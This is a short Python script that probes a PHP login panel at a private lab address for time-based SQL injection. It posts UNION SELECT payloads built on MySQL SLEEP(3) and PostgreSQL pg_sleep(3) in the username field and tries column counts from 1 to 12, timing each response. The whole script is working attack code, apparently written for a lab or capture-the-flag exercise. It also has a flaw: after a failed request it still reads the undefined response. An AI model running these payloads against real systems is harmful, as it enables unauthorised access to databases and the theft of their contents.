import requests,time
url="http://172.17.0.2/panel/index.php"
def test(p, field="username", label=""):
    data={"username":"x","password":"y"}
    data[field]=p
    t=time.time()
    try:
        r=requests.post(url,data=data,timeout=8)
        dt=time.time()-t
    except Exception as e:
        dt=99
    return dt, r
for dbms,tpl in [
 ("mysql_sleep","' UNION SELECT {cols}-- -"),
 ("pg_sleep","' UNION SELECT {cols}-- -"),
]:
    for n in range(1,13):
        if dbms=="mysql_sleep":
            cols=["NULL"]*n; cols[0]="SLEEP(3)"
        else:
            cols=["NULL"]*n; cols[0]="(SELECT 1 FROM pg_sleep(3))"
        p=tpl.format(cols=",".join(cols))
        dt,r=test(p)
        print(f"{dbms:12s} ncols={n:2d} dt={dt:5.2f}s code={r.status_code} len={len(r.content)}")
